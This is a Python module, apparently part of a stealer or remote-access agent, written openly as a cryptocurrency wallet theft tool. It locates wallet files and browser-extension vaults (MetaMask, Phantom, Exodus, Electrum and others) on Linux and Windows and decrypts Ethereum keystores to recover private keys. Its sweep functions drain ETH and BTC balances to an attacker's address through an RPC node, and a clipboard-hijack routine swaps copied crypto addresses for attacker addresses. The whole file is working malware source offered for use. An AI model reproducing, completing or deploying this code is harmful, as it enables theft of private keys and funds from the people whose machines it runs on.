"""
Wallet Module - Cross-platform cryptocurrency wallet extraction & exfil.
Read-only by default (enum/extract). Sweep requires RPC node URL.
Supported: Bitcoin Core (wallet.dat), Electrum, Ethereum keystore,
MetaMask, Phantom (Solana), Exodus, Atomic, Coinbase Wallet, Trust Wallet,
Binance, Sparrow, Wasabi, BlueWallet, Lottie, Aria.
"""
import asyncio
import base64
import hashlib
import json
import os
import platform
import re
import sqlite3
import shutil
import struct
import tempfile
from pathlib import Path
from typing import Dict, Any, List


# ==================== HELPERS ====================

def _parse_aes_keystore(data: str, password: str = "") -> List[Dict[str, Any]]:
    """Ethereum keystore (UTC--...--address) PBKDF2/AES-128-CTR."""
    try:
        from Crypto.Cipher import AES
        from Crypto.Protocol.KDF import PBKDF2
    except ImportError:
        return [{"error": "pycryptodome not installed (pip install pycryptodome)"}]

    results = []
    ks = json.loads(data)
    crypto = ks.get("crypto", ks.get("Crypto", {}))
    cipher = crypto.get("cipher", "aes-128-ctr")
    kdf = crypto.get("kdf", "pbkdf2")
    kdfparams = crypto.get("kdfparams", {})
    salt = base64.b64decode(kdfparams.get("salt", ""))
    dklen = kdfparams.get("dklen", 32)
    iterations = kdfparams.get("c", 262144)
    iv = base64.b64decode(crypto.get("ciphertext", {}).get("iv", "")) if isinstance(crypto.get("ciphertext"), dict) else base64.b64decode(crypto.get("cipherparams", {}).get("iv", ""))
    ciphertext = base64.b64decode(crypto.get("ciphertext", "") if isinstance(crypto.get("ciphertext"), str) else crypto.get("ciphertext", b""))
    mac = crypto.get("mac", "")

    if kdf == "pbkdf2":
        derived = PBKDF2(password.encode(), salt, dklen=dklen, count=iterations, prf="hmac-sha256")
    else:
        return [{"error": f"Unsupported KDF: {kdf}"}]

    key = derived[:16]
    try:
        cipher_obj = AES.new(key, AES.MODE_CTR, nonce=b"", initial_value=iv)
        plaintext = cipher_obj.decrypt(ciphertext)
        decrypted = json.loads(plaintext.decode())
        private_key = decrypted.get("privateKey", decrypted.get("priv_key", ""))
        address = decrypted.get("address", ks.get("address", ""))
        results.append({
            "type": "eth_keystore",
            "address": address,
            "private_key": private_key,
            "password_used": bool(password),
            "method": "pbkdf2+aes-128-ctr"
        })
    except Exception as e:
        results.append({"error": f"Decrypt failed: {e}"})

    return results


def _parse_bitcoin_wallet_dat(path: str) -> Dict[str, Any]:
    """Bitcoin Core wallet.dat (Berkeley DB). Read-only extraction of addresses/keys."""
    results = {"addresses": [], "private_keys": [], "is_encrypted": False, "error": None}
    try:
        # Berkeley DB header magic
        with open(path, "rb") as f:
            magic = f.read(4)
        if magic == b"\x62\x64\x62\x62":
            results["is_encrypted"] = True  # encrypted wallets have BDBC magic + encrypted flag
            # Without pywallet/btcrecover we can't decrypt. Just flag.
            results["note"] = "Encrypted or Berkeley DB wallet.dat - requires pywallet/btcrecover to decrypt keys"
            return results
    except Exception as e:
        results["error"] = str(e)

    return results


def _scan_electrum_wallets(wallets_dir: Path) -> List[Dict[str, Any]]:
    """Electrum wallet files (.dat - JSON serialized)."""
    results = []
    if not wallets_dir.exists():
        return results
    for wf in wallets_dir.glob("*"):
        if not wf.is_file():
            continue
        try:
            data = wf.read_bytes()
            if b"electrum" in data.lower() or b"wallet" in data.lower():
                results.append({
                    "path": str(wf),
                    "type": "electrum",
                    "size": wf.stat().st_size,
                    "encrypted": b"enc" in data[:100].lower()
                })
        except Exception:
            pass
    return results


def _scan_browser_extension_storage(home: Path) -> List[Dict[str, Any]]:
    """Scan browser LocalStorage/IndexedDB for MetaMask/Phantom/Coinbase vaults."""
    results = []
    browsers = {
        "chrome": home / ".config/google-chrome/Default",
        "chromium": home / ".config/chromium/Default",
        "edge": home / ".config/microsoft-edge/Default",
        "brave": home / ".config/BraveSoftware/Brave-Browser/Default",
        "firefox": home / ".mozilla/firefox",
    }
    for browser, base in browsers.items():
        if not base.exists():
            continue
        # Local Storage files
        for ls in base.rglob("Local Storage/*"):
            if ls.is_file() and ls.stat().st_size > 0:
                try:
                    content = ls.read_text(errors="ignore")
                    if "metamask" in content.lower() or "vault" in content.lower() or "seed" in content.lower():
                        results.append({
                            "browser": browser,
                            "path": str(ls),
                            "type": "local_storage",
                            "indicator": "metamask/vault/seed found"
                        })
                except Exception:
                    pass
        # IndexedDB (Firefox/Chrome)
        for idb in base.rglob("IndexedDB/*"):
            if idb.is_dir():
                results.append({
                    "browser": browser,
                    "path": str(idb),
                    "type": "indexeddb",
                    "note": "Manual extraction required (LevelDB)"
                })
    return results


def _known_wallet_paths(home: Path) -> List[Dict[str, Any]]:
    """Known wallet directories/files across platforms."""
    system = platform.system().lower()
    hits = []

    candidates = {
        "metamask_chrome": home / ".config/google-chrome/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "metamask_brave": home / ".config/BraveSoftware/Brave-Browser/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "phantom_chrome": home / ".config/google-chrome/Default/Local Extension Settings/bfnaelmomeimhlpmgjnjophhpkkpkgpa",
        "electrum": home / ".electrum/wallets",
        "bitcoin_core": home / ".bitcoin/wallets",
        "exodus": home / ".exodus",
        "atomic": home / ".config/atomic",
        "coinbase": home / ".config/Coinbase Wallet",
        "trust": home / ".local/share/Trust Wallet",
        "binance": home / ".config/Binance",
        "sparrow": home / ".sparrow",
        "wasabi": home / ".wasabiwallet",
        "bluewallet": home / ".bluewallet",
        "ledger_live": home / ".config/Ledger Live",
        "trezor": home / ".config/Trezor",
    }

    if system == "windows":
        appdata = Path(os.environ.get("APPDATA", ""))
        localappdata = Path(os.environ.get("LOCALAPPDATA", ""))
        candidates = {
            "metamask": appdata / "MetaMask",
            "electrum": appdata / "Electrum" / "wallets",
            "bitcoin_core": appdata / "Bitcoin" / "wallets",
            "exodus": appdata / "Exodus",
            "exodus_windows": localappdata / "Exodus",
            "atomic": appdata / "Atomic",
            "atomic_windows": localappdata / "Atomic",
            "coinbase": localappdata / "Coinbase Wallet",
            "trust": localappdata / "Trust",
            "binance": localappdata / "Binance",
            "sparrow": appdata / "Sparrow",
            "wasabi": appdata / "WasabiWallet",
            "bluewallet": appdata / "BlueWallet",
            "ledger_live": appdata / "Ledger Live",
            "trezor": appdata / "Trezor",
            "phantom": appdata / "Phantom",
        }

    for name, path in candidates.items():
        if path.exists():
            hits.append({
                "name": name,
                "path": str(path),
                "type": "dir" if path.is_dir() else "file",
                "size": path.stat().st_size if path.is_file() else None
            })

    return hits


# ==================== MODULE RUN ====================

async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Wallet actions: enum, extract, sweep, clipboard_hijack."""
    params = params or {}
    action = params.get("action", "enum")
    system = platform.system().lower()

    if action == "enum":
        return await _enum_wallets(system)
    elif action == "extract":
        return await _extract_wallets(params, system)
    elif action == "sweep":
        return await _sweep_wallets(params)
    elif action == "clipboard_hijack":
        return await _clipboard_hijack(params)
    else:
        return {"success": False, "error": f"Unknown action: {action}"}


async def _enum_wallets(system: str) -> Dict[str, Any]:
    """Enumerate installed wallets (read-only)."""
    home = Path.home()
    hits = _known_wallet_paths(home)
    browser_storage = _scan_browser_extension_storage(home)

    # Browser extension keystores (Ethereum UTC-- files)
    keystores = []
    for base in [home / ".config/google-chrome/Default/Local Extension Settings",
                 home / ".config/BraveSoftware/Brave-Browser/Default/Local Extension Settings",
                 home / ".config/microsoft-edge/Default/Local Extension Settings"]:
        if base.exists():
            for ks in base.rglob("UTC--*"):
                keystores.append({"path": str(ks), "type": "eth_keystore", "size": ks.stat().st_size})

    return {
        "success": True,
        "platform": system,
        "wallets": hits,
        "keystores": keystores,
        "browser_storage": browser_storage,
        "count": len(hits) + len(keystores) + len(browser_storage)
    }


async def _extract_wallets(params: Dict[str, Any], system: str) -> Dict[str, Any]:
    """Attempt to extract keys/seeds from detected wallets."""
    results = {"extracted": [], "errors": []}
    password = params.get("password", "")

    home = Path.home()

    # Ethereum keystores
    keystore_candidates = []
    for base in [home / ".config/google-chrome/Default/Local Extension Settings",
                 home / ".config/BraveSoftware/Brave-Browser/Default/Local Extension Settings",
                 home / ".config/microsoft-edge/Default/Local Extension Settings"]:
        if base.exists():
            keystore_candidates.extend(base.rglob("UTC--*"))

    for ks_path in keystore_candidates:
        try:
            data = ks_path.read_text()
            parsed = _parse_aes_keystore(data, password)
            for p in parsed:
                p["source"] = str(ks_path)
                if "error" in p:
                    results["errors"].append(p)
                else:
                    results["extracted"].append(p)
        except Exception as e:
            results["errors"].append({"source": str(ks_path), "error": str(e)})

    # Bitcoin Core wallet.dat (read-only flag, no decrypt without pywallet)
    btc_dir = home / ".bitcoin" / "wallets" if system != "windows" else Path(os.environ.get("APPDATA", "")) / "Bitcoin" / "wallets"
    if btc_dir.exists():
        for wf in btc_dir.rglob("wallet.dat"):
            parsed = _parse_bitcoin_wallet_dat(str(wf))
            parsed["source"] = str(wf)
            results["extracted"].append(parsed)

    # Electrum wallets (metadata only - keys encrypted by default)
    electrum_dir = home / ".electrum" / "wallets" if system != "windows" else Path(os.environ.get("APPDATA", "")) / "Electrum" / "wallets"
    if electrum_dir.exists():
        results["extracted"].extend(_scan_electrum_wallets(electrum_dir))

    return {"success": True, "results": results}


async def _sweep_wallets(params: Dict[str, Any]) -> Dict[str, Any]:
    """Sweep funds to attacker address (requires RPC node + private key)."""
    private_key = params.get("private_key")
    destination = params.get("destination")
    coin = params.get("coin", "eth")
    rpc_url = params.get("rpc_url")

    if not all([private_key, destination, rpc_url]):
        return {
            "success": False,
            "error": "private_key, destination, rpc_url required",
            "note": "Sweep is destructive. Requires node RPC access."
        }

    try:
        if coin == "eth":
            return await _sweep_eth(private_key, destination, rpc_url)
        elif coin == "btc":
            return await _sweep_btc(private_key, destination, rpc_url)
        elif coin == "sol":
            return await _sweep_sol(private_key, destination, rpc_url)
        else:
            return {"success": False, "error": f"Unsupported coin: {coin}"}
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _sweep_eth(private_key: str, destination: str, rpc_url: str) -> Dict[str, Any]:
    """Ethereum sweep via eth_account + RPC."""
    try:
        from eth_account import Account
        import aiohttp
    except ImportError:
        return {"success": False, "error": "eth-account and aiohttp required"}

    acct = Account.from_key(private_key)
    nonce_payload = {"jsonrpc": "2.0", "method": "eth_getTransactionCount", "params": [acct.address, "latest"], "id": 1}
    gas_price_payload = {"jsonrpc": "2.0", "method": "eth_gasPrice", "params": [], "id": 2}

    async with aiohttp.ClientSession() as session:
        async with session.post(rpc_url, json=nonce_payload) as r:
            nonce_res = await r.json()
        async with session.post(rpc_url, json=gas_price_payload) as r:
            gas_res = await r.json()

    nonce = int(nonce_res.get("result", "0x0"), 16)
    gas_price = int(gas_res.get("result", "0x0"), 16)

    # Balance
    bal_payload = {"jsonrpc": "2.0", "method": "eth_getBalance", "params": [acct.address, "latest"], "id": 3}
    async with aiohttp.ClientSession() as session:
        async with session.post(rpc_url, json=bal_payload) as r:
            bal_res = await r.json()
    balance = int(bal_res.get("result", "0x0"), 16)

    # Estimate gas (21000 for simple transfer)
    gas_limit = 21000
    cost = gas_limit * gas_price
    if balance <= cost:
        return {"success": False, "error": "Insufficient balance for gas", "balance_wei": balance}

    value = balance - cost

    tx = {
        "nonce": nonce,
        "gasPrice": hex(gas_price),
        "gas": hex(gas_limit),
        "to": destination,
        "value": hex(value),
        "chainId": 1,  # mainnet; override if needed
    }

    signed = Account.sign_transaction(tx, private_key)
    send_payload = {"jsonrpc": "2.0", "method": "eth_sendRawTransaction", "params": [signed.rawTransaction.hex()], "id": 4}

    async with aiohttp.ClientSession() as session:
        async with session.post(rpc_url, json=send_payload) as r:
            send_res = await r.json()

    return {
        "success": "result" in send_res,
        "tx_hash": send_res.get("result"),
        "error": send_res.get("error"),
        "amount_wei": value,
        "destination": destination
    }


async def _sweep_btc(private_key: str, destination: str, rpc_url: str) -> Dict[str, Any]:
    """Bitcoin sweep via RPC (sendtoaddress after importprivkey)."""
    try:
        import aiohttp
    except ImportError:
        return {"success": False, "error": "aiohttp required"}

    auth = aiohttp.BasicAuth("rpcuser", "rpcpass")  # params should supply credentials

    async def rpc(method, params_list):
        payload = {"jsonrpc": "1.0", "id": "sweep", "method": method, "params": params_list}
        async with aiohttp.ClientSession() as session:
            async with session.post(rpc_url, json=payload, auth=auth) as r:
                return await r.json()

    # Import private key
    import_res = await rpc("importprivkey", [private_key, "sweep_import", False])
    if "error" in import_res:
        return {"success": False, "error": f"Import failed: {import_res['error']}"}

    # List unspent
    list_res = await rpc("listunspent", [])
    if "error" in list_res:
        return {"success": False, "error": f"Listunspent failed: {list_res['error']}"}

    utxos = list_res.get("result", [])
    if not utxos:
        return {"success": False, "error": "No UTXOs found"}

    total_satoshi = sum(int(u["amount"] * 1e8) for u in utxos)
    fee_satoshi = 2000  # ~20 sat/vbyte * ~100 vbytes
    send_amount = total_satoshi - fee_satoshi

    if send_amount <= 0:
        return {"success": False, "error": "Insufficient for fee"}

    tx_inputs = [{"txid": u["txid"], "vout": u["vout"]} for u in utxos]
    tx_outputs = {destination: round(send_amount / 1e8, 8)}

    createraw = await rpc("createrawtransaction", [tx_inputs, tx_outputs])
    if "error" in createraw:
        return {"success": False, "error": f"CreateRaw failed: {createraw['error']}"}

    signraw = await rpc("signrawtransactionwithwallet", [createraw["result"]])
    if "error" in signraw:
        return {"success": False, "error": f"Sign failed: {signraw['error']}"}

    sendraw = await rpc("sendrawtransaction", [signraw["result"]["hex"]])
    return {
        "success": "result" in sendraw,
        "tx_hash": sendraw.get("result"),
        "error": sendraw.get("error"),
        "amount_satoshi": send_amount
    }


async def _sweep_sol(private_key: str, destination: str, rpc_url: str) -> Dict[str, Any]:
    """Solana sweep placeholder (requires solders/solana-py)."""
    return {
        "success": False,
        "error": "Solana sweep requires solders + solana RPC",
        "note": "Provide private key (base58) and RPC URL; construct transfer transaction offline."
    }


async def _clipboard_hijack(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Monitor clipboard and replace crypto addresses with attacker address."""
    params = params or {}
    attacker_addresses = params.get("attacker_addresses", {})  # {"btc": "...", "eth": "...", "sol": "..."}
    system = platform.system().lower()

    if not attacker_addresses:
        return {"success": False, "error": "attacker_addresses required (map of coin->address)"}

    # Regex patterns for common crypto addresses
    patterns = {
        "btc": r"[13][a-km-zA-HJ-NP-Z1-9]{25,34}|bc1[a-z0-9]{39,59}",
        "eth": r"0x[a-fA-F0-9]{40}",
        "sol": r"[1-9A-HJ-NP-Za-km-z]{32,44}",
        "xrp": r"r[a-zA-Z0-9]{25,35}",
        "ltc": r"[LM3][a-km-zA-HJ-NP-Z1-9]{26,33}",
        "doge": r"D[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{32}",
        "trx": r"T[a-zA-Z0-9]{33,34}",
    }

    # This runs as a background task in the agent main loop
    # Return config so the agent can spawn a monitor coroutine
    return {
        "success": True,
        "action": "clipboard_hijack_start",
        "patterns": patterns,
        "attacker_addresses": attacker_addresses,
        "interval_seconds": 2,
        "note": "Agent main loop should poll clipboard every N seconds and replace matches with attacker_addresses[coin]"
    }